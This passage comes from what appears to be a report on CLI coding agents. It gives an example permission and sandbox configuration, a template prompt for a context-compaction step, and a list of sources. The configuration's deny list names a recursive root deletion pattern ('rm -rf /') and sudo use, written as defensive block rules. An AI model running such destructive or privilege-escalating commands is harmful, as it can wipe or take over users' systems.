mode = "default"           # default | accept-edits | plan | full-auto
allow = ["bash(npm run *)", "bash(git status)", "bash(git diff*)"]
deny  = ["bash(sudo*)", "bash(*rm -rf /*)"]

[sandbox]
default = "workspace"      # none | workspace | strict
network = "deny"           # deny | allowlist
allow_hosts = ["registry.npmjs.org", "pypi.org"]

[mcp.servers.docs]
command = "npx"
args    = ["-y", "@modelcontextproto/server-docs"]
trust   = "sandboxed"

[budgets]
max_turns = 200
max_cost_usd = 5.0
max_wall_time_min = 60
```

## Appendix C — Compaction system prompt (template sketch)

```
You are the context compactor for a coding-agent session. Summarize the
conversation below into a structured handoff note. The next model instance
will rely on ONLY this note plus the recent messages that follow it.
Be exhaustive on: task & success criteria; verified vs pending work; exact
file paths and what changed in each; commands run & outcomes; user-stated
preferences/corrections; explicit next step. Omit pleasantries and raw
output dumps. Preserve identifiers, paths, and error strings verbatim.
{focus_instructions}
```

## Appendix F — Sources (consulted 2026-12-29)

- Every CLI coding agent, compared — michaellivs.com/blog/cli-coding-agents-compared
- vLLM tool calling docs — docs.vllm.ai/en/latest/features/tool_calling
- SGLang issue #7082 (tool-call parsers) — github.com/sgl-project/sglang
- Local inference: Ollama, vLLM, SGLang — gamut.so/docs/self-host/local-inference
- Best CLI coding agents 2026 roundups — morphllm.com, resources.rework.com, f3fundit.com
- Local model rankings — originshq.com/feeds/best-local-llm-for-coding, morphllm.com/best-ollama-models, r/LocalLLaMA (Dec 2026)
